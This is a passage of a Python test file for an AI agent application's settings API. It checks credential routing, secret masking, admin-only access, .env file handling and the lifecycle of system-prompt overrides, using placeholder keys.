    assert agent.graph_rebuilds == ["sync", "async"]


def test_patch_settings_can_clear_reasoning_effort(
    tmp_path: Path,
    monkeypatch,
):
    """Explicit null resets a saved effort (e.g. "off") to provider defaults."""
    (tmp_path / ".env").write_text("LLM_REASONING_EFFORT=off\n", encoding="utf-8")
    monkeypatch.setenv("LLM_REASONING_EFFORT", "off")
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        llm_reasoning_effort="off",
    )
    client, agent, token, provider = _client(
        monkeypatch,
        tmp_path,
        settings=settings,
    )

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_reasoning_effort": None},
    )

    assert response.status_code == 200
    assert response.json()["updated"] == ["llm_reasoning_effort"]
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert "LLM_REASONING_EFFORT=off" not in env_text
    assert "LLM_REASONING_EFFORT=" in env_text
    assert os.environ["LLM_REASONING_EFFORT"] == ""
    assert provider.cache_clear_count == 1
    assert agent.settings.llm_reasoning_effort is None
    assert agent.graph_rebuilds == ["sync", "async"]


def test_patch_settings_rejects_invalid_compact_token_threshold(
    tmp_path: Path,
    monkeypatch,
):
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={
            "compact_threshold_mode": "tokens",
            "compact_threshold_tokens": 999,
        },
    )

    assert response.status_code == 422
    assert not (tmp_path / ".env").exists()


def test_patch_settings_updates_user_timezone_without_graph_rebuild(
    tmp_path: Path,
    monkeypatch,
):
    monkeypatch.delenv("USER_TIMEZONE", raising=False)
    (tmp_path / ".env").write_text("USER_TIMEZONE=UTC\n", encoding="utf-8")
    client, agent, token, provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"user_timezone": "Europe/London"},
    )

    assert response.status_code == 200
    assert response.json()["updated"] == ["user_timezone"]
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert "USER_TIMEZONE=Europe/London" in env_text
    assert os.environ["USER_TIMEZONE"] == "Europe/London"
    assert provider.cache_clear_count == 1
    # Timestamps render per turn from settings; no graph rebuild involved.
    assert agent.graph_rebuilds == []


def test_patch_settings_rejects_unknown_timezone(
    tmp_path: Path,
    monkeypatch,
):
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"user_timezone": "Middle/Nowhere"},
    )

    assert response.status_code == 422
    assert not (tmp_path / ".env").exists()


def test_patch_settings_hot_reloads_tool_timeout_and_rebuilds_graphs(
    tmp_path: Path,
    monkeypatch,
):
    monkeypatch.delenv("TOOL_TIMEOUT", raising=False)
    (tmp_path / ".env").write_text("TOOL_TIMEOUT=300\n", encoding="utf-8")
    client, agent, token, provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"tool_timeout": 600},
    )

    assert response.status_code == 200
    assert response.json()["updated"] == ["tool_timeout"]
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert "TOOL_TIMEOUT=600" in env_text
    assert provider.cache_clear_count == 1
    # tool_timeout is baked into SafeToolNode at graph build (see
    # _GRAPH_REBUILD_FIELDS), so a hot PATCH must rebuild.
    assert agent.graph_rebuilds == ["sync", "async"]


def test_patch_settings_rejects_out_of_range_tool_timeout(
    tmp_path: Path,
    monkeypatch,
):
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"tool_timeout": 5},
    )

    assert response.status_code == 422
    assert not (tmp_path / ".env").exists()


def test_patch_settings_routes_generic_llm_api_key_to_provider_slot(
    tmp_path: Path,
    monkeypatch,
):
    # The generic slot must land in the SELECTED provider's declared key var
    # (GROQ_API_KEY here), mirroring the CLI finalize, and behave like every
    # other credential write: rebuild the graphs, never echo the secret.
    monkeypatch.delenv("GROQ_API_KEY", raising=False)
    (tmp_path / ".env").write_text("LLM_MODEL=old-model\n", encoding="utf-8")
    client, agent, token, provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={
            "llm_provider": "groq",
            "llm_model": "llama-test",
            "llm_api_key": "gsk-secret-test",
        },
    )

    assert response.status_code == 200
    body = response.json()
    assert set(body["updated"]) == {"llm_provider", "llm_model", "llm_api_key"}
    assert "gsk-secret-test" not in response.text
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert "GROQ_API_KEY=gsk-secret-test" in env_text
    assert "LLM_API_KEY" not in env_text
    assert os.environ["GROQ_API_KEY"] == "gsk-secret-test"
    assert provider.cache_clear_count == 1
    assert agent.graph_rebuilds == ["sync", "async"]


def test_patch_settings_generic_llm_api_key_uses_current_provider_for_rotation(
    tmp_path: Path,
    monkeypatch,
):
    # Key-only rotation (no llm_provider in the payload) resolves against the
    # currently configured provider. FakeSettings defaults to anthropic, whose
    # first declared slot is the direct key.
    monkeypatch.delenv("ANTHROPIC_DIRECT_API_KEY", raising=False)
    (tmp_path / ".env").write_text("LLM_MODEL=claude-test\n", encoding="utf-8")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_api_key": "sk-ant-rotated"},
    )

    assert response.status_code == 200
    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert "ANTHROPIC_DIRECT_API_KEY=sk-ant-rotated" in env_text
    assert "sk-ant-rotated" not in response.text


def test_patch_settings_generic_llm_api_key_rejects_unknown_provider(
    tmp_path: Path,
    monkeypatch,
):
    # A provider outside the registry has no declared key slot, so storing the
    # key would write a dotenv line nothing reads. The applier must refuse with
    # a clear 400 instead of silently dropping the secret.
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_provider": "not-a-registered-provider", "llm_api_key": "sk-lost"},
    )

    assert response.status_code == 400
    assert "sk-lost" not in response.text
    env_path = tmp_path / ".env"
    if env_path.exists():
        assert "sk-lost" not in env_path.read_text(encoding="utf-8")


def test_get_rag_catalog_serves_the_setup_catalog(
    tmp_path: Path,
    monkeypatch,
):
    # One source of truth: the endpoint must serve the same options the CLI
    # wizard renders from setup/rag_catalog.py, so a GUI cannot drift.
    from nymeria.setup.rag_catalog import (
        EMBEDDERS,
        QUICKSTART_EMBEDDER,
        QUICKSTART_RERANKER,
        RERANKERS,
    )

    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get("/settings/rag/catalog", headers=_auth(token))

    assert response.status_code == 200
    body = response.json()
    assert [e["id"] for e in body["embedders"]] == [opt.id for opt in EMBEDDERS]
    assert [r["id"] for r in body["rerankers"]] == [opt.id for opt in RERANKERS]
    cohere = next(e for e in body["embedders"] if e["id"] == "premium-cohere")
    assert cohere["provider"] == "cohere"
    assert cohere["model"] == "embed-v4.0"
    assert cohere["dimensions"] == 1024
    voyage = next(e for e in body["embedders"] if e["id"] == "premium-voyage-large")
    assert voyage["base_url"] == "https://api.voyageai.com/v1"
    assert voyage["input_type"] == "voyage"
    assert body["quickstart_embedder"] == QUICKSTART_EMBEDDER
    assert body["quickstart_reranker"] == QUICKSTART_RERANKER
    assert body["combos"], "recommended combos must be served"


def test_get_settings_reports_timezone_tool_timeout_and_embedding_endpoint(
    tmp_path: Path,
    monkeypatch,
):
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        user_timezone="Australia/Brisbane",
        tool_timeout=450,
        embedding_base_url="https://api.voyageai.com/v1",
        embedding_input_type="voyage",
    )
    client, _agent, token, _provider = _client(
        monkeypatch,
        tmp_path,
        settings=settings,
    )

    response = client.get("/settings", headers=_auth(token))

    assert response.status_code == 200
    body = response.json()
    assert body["user_timezone"] == "Australia/Brisbane"
    assert body["tool_timeout"] == 450
    assert body["embedding_base_url"] == "https://api.voyageai.com/v1"
    assert body["embedding_input_type"] == "voyage"


def test_patch_settings_accepts_provider_credentials_without_echoing_secrets(
    tmp_path: Path,
    monkeypatch,
):
    for env_var in (
        "ANTHROPIC_API_KEY",
        "ANTHROPIC_DIRECT_API_KEY",
        "OPENAI_API_KEY",
        "OPENAI_DIRECT_API_KEY",
        "OPENROUTER_API_KEY",
        "EMBEDDING_API_KEY",
        "GEMINI_API_KEY",
        "GEMINI_DIRECT_API_KEY",
        "PERPLEXITY_API_KEY",
    ):
        monkeypatch.delenv(env_var, raising=False)

    (tmp_path / ".env").write_text(
        "OPENAI_API_KEY=old-openai-key\n",
        encoding="utf-8",
    )
    client, agent, token, provider = _client(monkeypatch, tmp_path)

    payload = {
        "anthropic_api_key": "cpx-anthropic-new",
        "anthropic_direct_api_key": "sk-ant-direct-new",
        "openai_api_key": "sk-openai-new",
        "openai_direct_api_key": "sk-openai-direct-new",
        "openrouter_api_key": "sk-or-new",
        "embedding_api_key": "sk-embedding-new",
        "gemini_api_key": "sk-gemini-new",
        "gemini_direct_api_key": "AIza-gemini-direct-new",
        "perplexity_api_key": "pplx-new",
    }

    response = client.patch("/settings", headers=_auth(token), json=payload)

    assert response.status_code == 200
    body = response.json()
    assert set(body["updated"]) == set(payload)
    for secret in payload.values():
        assert secret not in response.text

    env_text = (tmp_path / ".env").read_text(encoding="utf-8")
    assert "ANTHROPIC_API_KEY=cpx-anthropic-new" in env_text
    assert "ANTHROPIC_DIRECT_API_KEY=sk-ant-direct-new" in env_text
    assert "OPENAI_API_KEY=sk-openai-new" in env_text
    assert "OPENAI_DIRECT_API_KEY=sk-openai-direct-new" in env_text
    assert "OPENROUTER_API_KEY=sk-or-new" in env_text
    assert "EMBEDDING_API_KEY=sk-embedding-new" in env_text
    assert "GEMINI_API_KEY=sk-gemini-new" in env_text
    assert "GEMINI_DIRECT_API_KEY=AIza-gemini-direct-new" in env_text
    assert "PERPLEXITY_API_KEY=pplx-new" in env_text
    assert os.environ["OPENAI_API_KEY"] == "sk-openai-new"
    assert provider.cache_clear_count == 1
    assert agent.settings.openai_api_key == "sk-openai-new"
    assert agent.graph_rebuilds == ["sync", "async"]


def test_patch_settings_provider_credentials_are_admin_only(
    tmp_path: Path,
    monkeypatch,
):
    monkeypatch.delenv("OPENAI_API_KEY", raising=False)
    client, agent, _admin_token, _provider = _client(monkeypatch, tmp_path)
    agent.accounts_repo.create_user("alice", "alice@example.com", "Alice")
    user_token = agent.accounts_repo.issue_token("alice")

    response = client.patch(
        "/settings",
        headers=_auth(user_token),
        json={"openai_api_key": "sk-user-should-not-write"},
    )

    assert response.status_code == 403
    env_path = tmp_path / ".env"
    if env_path.exists():
        assert "sk-user-should-not-write" not in env_path.read_text(encoding="utf-8")


def test_patch_settings_preserves_untouched_lines_and_writes_0600(
    tmp_path: Path,
    monkeypatch,
):
    # Reconfigure must overlay only the changed key onto the existing file: the
    # hand-written comment, the credential-vault key, and unrelated lines survive
    # verbatim, and the env file (which holds secrets) is rewritten 0600. Both go
    # through the shared writer in `config/env_file.py`.
    monkeypatch.delenv("LLM_MODEL", raising=False)
    env_path = tmp_path / ".env"
    env_path.write_text(
        "# hand-written config, keep me\n"
        "NYMERIA_SECRETS_KEY=k7Jn-3xQp9_aB2cD4eF6gH8iJ0kL2mN4oP6qR8sT0u=\n"
        "LLM_MODEL=old-model\n"
        "SOME_UNMANAGED_KEY=leave-this-alone\n",
        encoding="utf-8",
    )
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings", headers=_auth(token), json={"llm_model": "new-model"}
    )

    assert response.status_code == 200
    env_text = env_path.read_text(encoding="utf-8")
    assert "LLM_MODEL=new-model" in env_text
    assert "LLM_MODEL=old-model" not in env_text
    assert "# hand-written config, keep me" in env_text
    assert "NYMERIA_SECRETS_KEY=k7Jn-3xQp9_aB2cD4eF6gH8iJ0kL2mN4oP6qR8sT0u=" in env_text
    assert "SOME_UNMANAGED_KEY=leave-this-alone" in env_text
    assert env_path.stat().st_mode & 0o777 == 0o600


def test_patch_settings_quotes_values_with_spaces(
    tmp_path: Path,
    monkeypatch,
):
    # A value with a space must be quoted so python-dotenv and compose parse it
    # whole. The pre-consolidation handler wrote it unquoted (a latent bug); this
    # is the regression guard. setenv registers LLM_MODEL for teardown cleanup.
    monkeypatch.setenv("LLM_MODEL", "old")
    env_path = tmp_path / ".env"
    env_path.write_text("LLM_MODEL=old\n", encoding="utf-8")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings", headers=_auth(token), json={"llm_model": "model with space"}
    )

    assert response.status_code == 200
    env_text = env_path.read_text(encoding="utf-8")
    assert 'LLM_MODEL="model with space"' in env_text
    # The quoted file value must reach os.environ UN-quoted, else the hot-reloaded
    # Settings (env source outranks dotenv) would carry literal quotes.
    assert os.environ["LLM_MODEL"] == "model with space"


def test_get_settings_does_not_return_provider_secret_fields(
    tmp_path: Path,
    monkeypatch,
):
    secrets = {
        "openai_api_key": "sk-get-openai",
        "anthropic_api_key": "sk-get-anthropic",
        "anthropic_direct_api_key": "sk-get-anthropic-direct",
        "openrouter_api_key": "sk-get-openrouter",
        "embedding_api_key": "sk-get-embedding",
        "gemini_api_key": "sk-get-gemini",
        "perplexity_api_key": "pplx-get-secret",
    }
    settings = FakeSettings(project_root=tmp_path, data_dir=tmp_path, **secrets)
    client, _agent, token, _provider = _client(
        monkeypatch,
        tmp_path,
        settings=settings,
    )

    response = client.get("/settings", headers=_auth(token))

    assert response.status_code == 200
    body = response.json()
    for field, secret in secrets.items():
        assert field not in body
        assert secret not in response.text


def test_get_settings_is_admin_only(
    tmp_path: Path,
    monkeypatch,
):
    client, agent, _admin_token, _provider = _client(monkeypatch, tmp_path)
    agent.accounts_repo.create_user("alice", "alice@example.com", "Alice")
    user_token = agent.accounts_repo.issue_token("alice")

    response = client.get("/settings", headers=_auth(user_token))

    assert response.status_code == 403


def test_env_settings_list_masks_provider_and_capability_keys(
    tmp_path: Path,
    monkeypatch,
):
    secrets = {
        "openai_api_key": "sk-env-openai-secret",
        "anthropic_api_key": "sk-env-anthropic-secret",
        "anthropic_direct_api_key": "sk-env-anthropic-direct-secret",
        "openrouter_api_key": "sk-env-openrouter-secret",
        "embedding_api_key": "sk-env-embedding-secret",
        "gemini_api_key": "sk-env-gemini-secret",
        "gemini_direct_api_key": "AIza-env-gemini-direct-secret",
        "openai_direct_api_key": "sk-env-openai-direct-secret",
        "perplexity_api_key": "pplx-env-secret",
    }
    settings = FakeSettings(project_root=tmp_path, data_dir=tmp_path, **secrets)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path, settings=settings)

    response = client.get("/settings/env", headers=_auth(token))

    assert response.status_code == 200
    entries_by_name = {entry["name"]: entry for entry in response.json()["entries"]}
    for field, secret in secrets.items():
        entry = entries_by_name[field]
        assert entry["is_secret"] is True
        assert entry["is_set"] is True
        assert entry["value"] != secret
        assert entry["value"].startswith(secret[:4])
        assert entry["value"].endswith(secret[-3:])
        assert "..." in entry["value"]
        assert secret not in response.text


def test_system_prompt_override_lifecycle(tmp_path: Path, monkeypatch):
    client, agent, admin_token, provider = _client(monkeypatch, tmp_path)
    agent.settings = provider.settings
    provider.settings.soul_path.write_text("DEFAULT SOUL", encoding="utf-8")

    # GET: the shipped default is in effect, no override.
    got = client.get("/settings/system-prompt", headers=_auth(admin_token))
    assert got.status_code == 200
    body = got.json()
    assert body["content"] == "DEFAULT SOUL"
    assert body["default_content"] == "DEFAULT SOUL"
    assert body["is_override"] is False

    # PUT: set an override and hot-reload the agent.
    put = client.put(
        "/settings/system-prompt",
        headers=_auth(admin_token),
        json={"content": "CUSTOM PERSONA"},
    )
    assert put.status_code == 200
    assert put.json()["content"] == "CUSTOM PERSONA"
    assert put.json()["is_override"] is True
    assert (
        provider.settings.system_prompt_override_path.read_text(encoding="utf-8")
        == "CUSTOM PERSONA"
    )
    assert agent.prompt_reloads == 1
    assert agent._base_system_prompt == "CUSTOM PERSONA"

    # GET reflects the override.
    assert (
        client.get("/settings/system-prompt", headers=_auth(admin_token)).json()["content"]
        == "CUSTOM PERSONA"
    )

    # DELETE: drop the override, restore the shipped default, reload again.
    deleted = client.delete("/settings/system-prompt", headers=_auth(admin_token))
    assert deleted.status_code == 200
    assert deleted.json()["is_override"] is False
    assert deleted.json()["content"] == "DEFAULT SOUL"
    assert not provider.settings.system_prompt_override_path.exists()
    assert agent.prompt_reloads == 2
    assert agent._base_system_prompt == "DEFAULT SOUL"

    # Blank PUT also clears the override.
    client.put(
        "/settings/system-prompt",
        headers=_auth(admin_token),
        json={"content": "X"},
    )
    blanked = client.put(
        "/settings/system-prompt",
        headers=_auth(admin_token),
        json={"content": "   "},
    )
    assert blanked.status_code == 200
    assert blanked.json()["is_override"] is False
    assert not provider.settings.system_prompt_override_path.exists()


def test_system_prompt_is_admin_only(tmp_path: Path, monkeypatch):
    client, agent, _admin_token, _provider = _client(monkeypatch, tmp_path)
    agent.accounts_repo.create_user("alice", "alice@example.com", "Alice")
    user_token = agent.accounts_repo.issue_token("alice")

    assert client.get("/settings/system-prompt", headers=_auth(user_token)).status_code == 403
    put = client.put(
        "/settings/system-prompt",
        headers=_auth(user_token),
        json={"content": "nope"},
    )
    assert put.status_code == 403


# -- H-4: env-var secret masking ------------------------------------------


def test_is_secret_setting_key_derivation():
    from nymeria.config.secret_keys import is_secret_setting_key

    # Suffix-derived secrets not necessarily in the explicit allowlist.
    for key in (
        "jwt_secret",
        "stripe_secret_key",
        "s3_secret_access_key",
        "twilio_auth_token",
        "sendgrid_api_key",
        "github_token",
        "hubspot_access_token",
        "crypto_sign_private_key",
        "some_app_password",
        "x_refresh_token",
    ):
        assert is_secret_setting_key(key) is True, key

    # Explicit allowlist entries whose names lack a credential suffix.
    for key in ("postgres_uri", "redis_url", "discord_webhook_url"):
        assert is_secret_setting_key(key) is True, key

    # Non-secret keys must NOT be masked (suffix matching, not substring).
    for key in (
        "llm_max_tokens",
        "max_output_tokens",
        "llm_base_url",
        "llm_model",
        "embedding_model",
        "watchdog_interval_minutes",
    ):
        assert is_secret_setting_key(key) is False, key


def test_get_env_var_masks_secret_by_default(monkeypatch, tmp_path):
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        openai_api_key="sk-secret-abcdef1234567890",
    )
    client, _agent, token, _provider = _client(monkeypatch, tmp_path, settings=settings)

    resp = client.get("/settings/env/openai_api_key", headers=_auth(token))
    assert resp.status_code == 200
    body = resp.json()
    assert body["is_secret"] is True
    assert body["value"] != "sk-secret-abcdef1234567890"
    assert "..." in body["value"]


def test_get_env_var_reveals_with_explicit_flag(monkeypatch, tmp_path):
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        openai_api_key="sk-secret-abcdef1234567890",
    )
    client, _agent, token, _provider = _client(monkeypatch, tmp_path, settings=settings)

    resp = client.get(
        "/settings/env/openai_api_key", params={"reveal": "true"}, headers=_auth(token)
    )
    assert resp.status_code == 200
    assert resp.json()["value"] == "sk-secret-abcdef1234567890"


def test_get_dream_prompts_returns_defaults_when_no_override(monkeypatch, tmp_path):
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    resp = client.get("/settings/dream-prompts", headers=_auth(token))
    assert resp.status_code == 200
    body = resp.json()
    assert body["system"]["is_override"] is False
    assert body["kickoff"]["is_override"] is False
    # Falls back to the loader's hardcoded default when no file is present.
    assert body["system"]["content"] == "default-dream-sys"
    assert body["kickoff"]["content"] == "default-dream-kickoff"


def test_update_dream_prompts_writes_and_clears_overrides(monkeypatch, tmp_path):
    client, _agent, token, provider = _client(monkeypatch, tmp_path)

    # Write the system override; leave kickoff untouched (omitted field).
    resp = client.put(
        "/settings/dream-prompts",
        json={"system": "MY DREAM SYSTEM"},
        headers=_auth(token),
    )
    assert resp.status_code == 200
    body = resp.json()
    assert body["system"]["content"] == "MY DREAM SYSTEM"
    assert body["system"]["is_override"] is True
    assert body["kickoff"]["is_override"] is False
    assert provider.settings.dream_prompt_override_path.exists()

    # Blank clears the override (resets to default).
    resp = client.put(
        "/settings/dream-prompts", json={"system": "  "}, headers=_auth(token)
    )
    assert resp.status_code == 200
    body = resp.json()
    assert body["system"]["is_override"] is False
    assert body["system"]["content"] == "default-dream-sys"
    assert not provider.settings.dream_prompt_override_path.exists()


def test_dream_prompts_require_admin(monkeypatch, tmp_path):
    client, agent, _admin_token, _provider = _client(monkeypatch, tmp_path)
    agent.accounts_repo.create_user(
        "bob", "bob@example.com", "Bob", role="user"
    )
    user_token = agent.accounts_repo.issue_token("bob")

    resp = client.get("/settings/dream-prompts", headers=_auth(user_token))
    assert resp.status_code == 403


def test_patch_settings_s3_credential_writes_aws_env_var(tmp_path: Path, monkeypatch):
    # The S3 fields map to AWS SDK names (the override table), and the Settings model
    # now reads them back from the same names. End-to-end: PATCHing s3_access_key_id
    # must land as AWS_ACCESS_KEY_ID in the env file, not S3_ACCESS_KEY_ID.
    # setenv (not delenv) so the os.environ write the applier makes is reverted on
    # teardown and cannot leak into other tests that load real Settings. Only the
    # var this request actually writes needs that: the export is scoped to the
    # request's own changes (#299), so the seeded LLM_MODEL line below is written
    # to the FILE and never to os.environ.
    monkeypatch.setenv("AWS_ACCESS_KEY_ID", "")
    monkeypatch.delenv("S3_ACCESS_KEY_ID", raising=False)
    env_path = tmp_path / ".env"
    env_path.write_text("LLM_MODEL=keep\n", encoding="utf-8")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings", headers=_auth(token), json={"s3_access_key_id": "AKIA-test-123"}
    )

    assert response.status_code == 200
    env_text = env_path.read_text(encoding="utf-8")
    assert "AWS_ACCESS_KEY_ID=AKIA-test-123" in env_text
    assert "S3_ACCESS_KEY_ID=" not in env_text
    assert "LLM_MODEL=keep" in env_text


def _backend_client(tmp_path: Path, settings: FakeSettings | None = None):
    """A CommandBackendClient (the in-process slash-command path) wired to fakes."""
    from nymeria.core.command_service import CommandBackendClient, _CommandBackendUser

    settings = settings or FakeSettings(project_root=tmp_path, data_dir=tmp_path)
    provider = FakeSettingsProvider(settings)
    agent = FakeAgent(tmp_path)
    user = _CommandBackendUser(id="admin", role="admin")
    return CommandBackendClient(agent, user=user, settings_fn=provider), agent


def test_command_backend_update_settings_writes_atomic_quoted_0600(
    tmp_path: Path, monkeypatch
):
    # The slash-command settings path (CommandBackendClient.update_settings) now shares
    # the PATCH applier, so it gains the Phase-1 guarantees its old inline write_text()
    # lacked: atomic 0600, quoted special-char values, untouched lines and the secrets
    # key preserved. setenv (not delenv) registers LLM_MODEL for teardown so the
    # applier's os.environ write is reverted and cannot leak into other tests.
    monkeypatch.setenv("LLM_MODEL", "old")
    env_path = tmp_path / ".env"
    env_path.write_text(
        "# keep me\n"
        "NYMERIA_SECRETS_KEY=k7Jn-3xQp9_aB2cD4eF6gH8iJ0kL2mN4oP6qR8sT0u=\n"
        "LLM_MODEL=old\n",
        encoding="utf-8",
    )
    backend, _agent = _backend_client(tmp_path)

    result = asyncio.run(backend.update_settings(llm_model="model with space"))

    assert result["restart_required"] is False
    assert result["updated"] == ["llm_model"]
    env_text = env_path.read_text(encoding="utf-8")
    assert 'LLM_MODEL="model with space"' in env_text
    assert "LLM_MODEL=old" not in env_text
    assert "# keep me" in env_text
    assert "NYMERIA_SECRETS_KEY=k7Jn-3xQp9_aB2cD4eF6gH8iJ0kL2mN4oP6qR8sT0u=" in env_text
    assert env_path.stat().st_mode & 0o777 == 0o600
    # The slash path shares the applier's os.environ sync, so the quoted file value
    # is un-quoted before reload (the bug this commit also fixes for this path).
    assert os.environ["LLM_MODEL"] == "model with space"


def test_command_backend_update_settings_reports_restart_and_rebuilds_graph(
    tmp_path: Path, monkeypatch
):
    # A restart-required key (embedding_provider) is flagged; an LLM field rebuilds the
    # agent graph, identical to the PATCH route (they share one applier now). setenv
    # registers both written vars for teardown so the applier's os.environ writes
    # (EMBEDDING_PROVIDER=cohere, LLM_MODEL=m2) cannot leak into Settings-loading tests.
    monkeypatch.setenv("EMBEDDING_PROVIDER", "openai")
    monkeypatch.setenv("LLM_MODEL", "m1")
    (tmp_path / ".env").write_text("EMBEDDING_PROVIDER=openai\n", encoding="utf-8")
    backend, agent = _backend_client(tmp_path)

    result = asyncio.run(
        backend.update_settings(embedding_provider="cohere", llm_model="m2")
    )

    assert result["restart_required"] is True
    assert agent.graph_rebuilds == ["sync", "async"]


def test_command_backend_get_settings_matches_route_payload(
    tmp_path: Path, monkeypatch
):
    # The two TurnExecutor shapes must agree: the in-process slash-command path
    # (CommandBackendClient.get_settings) and GET /settings now share one
    # serializer, so their payloads are identical. This is the durable guard that
    # the dict can never silently drift behind the route again (the F4 bug, where
    # it had fallen ~20 fields behind). Set non-default values on several of the
    # previously-missing fields so this proves value parity, not just shape.
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        llm_background_model="openai:gpt-bg",
        llm_background_base_url="http://bg.example",
        dynamic_tool_binding=True,
        llm_fallback_hold_seconds=99,
        llm_fallback_switch_mode="ask",
        llm_fallback_prompt_timeout_seconds=120,
        llm_refusal_swap_mode="auto",
        dream_default_min_interval_hours=3,
        dream_default_model="anthropic:claude-dream",
        embedding_provider="cohere",
        embedding_model="embed-v3",
        embedding_dimensions=512,
        rag_retrieval_mode="vector",
        rag_rerank_enabled=True,
        rag_rerank_provider="cohere",
        rag_rerank_model="rerank-v3",
    )
    client, _agent, token, _provider = _client(monkeypatch, tmp_path, settings=settings)
    backend, _backend_agent = _backend_client(tmp_path, settings=settings)

    route_json = client.get("/settings", headers=_auth(token)).json()
    backend_dict = asyncio.run(backend.get_settings())

    assert backend_dict == route_json


def test_command_backend_get_settings_key_set_matches_response_model(
    tmp_path: Path,
):
    # Tripwire independent of the route plumbing: the in-process dict must carry
    # exactly the ServerSettingsResponse field set. A future hand-built dict that
    # drops a field fails here even if no route test is wired for it.
    from nymeria.api.schemas.settings import ServerSettingsResponse

    backend, _agent = _backend_client(tmp_path)

    backend_dict = asyncio.run(backend.get_settings())

    assert set(backend_dict.keys()) == set(ServerSettingsResponse.model_fields)


def test_command_backend_get_settings_carries_previously_missing_fields(
    tmp_path: Path,
):
    # Direct proof the drift is closed: the fields the old 49-key dict omitted now
    # round-trip their real values through the in-process path (they used to
    # resolve to None for /model, /doctor, etc. in the slim shape).
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        llm_background_model="openai:gpt-bg",
        dynamic_tool_binding=True,
        embedding_provider="cohere",
        rag_rerank_model="rerank-v3",
        dream_default_model="anthropic:claude-dream",
    )
    backend, _agent = _backend_client(tmp_path, settings=settings)

    backend_dict = asyncio.run(backend.get_settings())

    assert backend_dict["llm_background_model"] == "openai:gpt-bg"
    # Cross-provider ref for the per-thread Background quick-pick.
    assert backend_dict["llm_background_model_resolved"] == "openai:gpt-bg"
    assert backend_dict["dynamic_tool_binding"] is True
    assert backend_dict["embedding_provider"] == "cohere"
    assert backend_dict["rag_rerank_model"] == "rerank-v3"
    assert backend_dict["dream_default_model"] == "anthropic:claude-dream"


def test_command_backend_get_env_vars_matches_route_payload(
    tmp_path: Path, monkeypatch
):
    # The two TurnExecutor shapes must agree: GET /settings/env (HTTP) and the
    # in-process CommandBackendClient.get_env_vars now share one serializer
    # (serialize_env_entries), so their payloads are byte-identical. Seed both a
    # suffix-only secret (groq_api_key) and a plain value so this proves masking +
    # label parity, not just shape.
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        groq_api_key="gsk-secret-abcdef1234567890",
        openai_api_key="sk-secret-abcdef1234567890",
        llm_model="claude-test-x",
    )
    client, _agent, token, _provider = _client(monkeypatch, tmp_path, settings=settings)
    backend, _backend_agent = _backend_client(tmp_path, settings=settings)

    route_json = client.get("/settings/env", headers=_auth(token)).json()
    backend_dict = asyncio.run(backend.get_env_vars())

    assert backend_dict == route_json


def test_command_backend_get_env_vars_masks_suffix_secret(tmp_path: Path):
    # Regression for the F4 leak: groq_api_key is a credential by *_api_key suffix
    # but is NOT in the explicit SECRET_SETTING_KEYS allowlist, so the old
    # in-process body (allowlist-only membership) printed it RAW while the HTTP
    # route masked it via the suffix-aware is_secret_setting_key. The shared serializer
    # now masks it on both shapes.
    raw = "gsk-secret-abcdef1234567890"
    settings = FakeSettings(
        project_root=tmp_path, data_dir=tmp_path, groq_api_key=raw
    )
    backend, _agent = _backend_client(tmp_path, settings=settings)

    backend_dict = asyncio.run(backend.get_env_vars())
    by_name = {e["name"]: e for e in backend_dict["entries"]}

    groq = by_name["groq_api_key"]
    assert groq["is_secret"] is True
    assert groq["value"] != raw
    assert "..." in groq["value"]
    assert groq["env_var"] == "GROQ_API_KEY"


def test_get_cached_models_includes_reasoning_effort_ladder(
    tmp_path: Path, monkeypatch
):
    """GET /models surfaces the static effort ladder for frontend warnings."""
    from nymeria.api.routers import settings as settings_router
    from nymeria.config.model_capabilities import ModelInfo

    monkeypatch.setattr(
        settings_router,
        "list_all_models",
        lambda: [
            ModelInfo(id="openai/gpt-5.5", name="GPT-5.5"),
            ModelInfo(id="x-ai/grok-4", name="Grok 4"),
            ModelInfo(id="claude-opus-4-8", name="Claude Opus 4.8"),
        ],
    )
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get("/models", headers=_auth(token))

    assert response.status_code == 200
    body = {entry["id"]: entry for entry in response.json()}
    # Provider-qualified ids are OpenRouter catalog entries: the ladder must
    # match the runtime clamp for openrouter threads (unified config), not
    # the native family ladder. x-ai/grok-4 would otherwise advertise a
    # max effort of "off" and trip a false frontend warning.
    assert body["openai/gpt-5.5"]["supported_reasoning_efforts"] == [
        "off", "low", "medium", "high", "xhigh",
    ]
    assert body["openai/gpt-5.5"]["max_reasoning_effort"] == "xhigh"
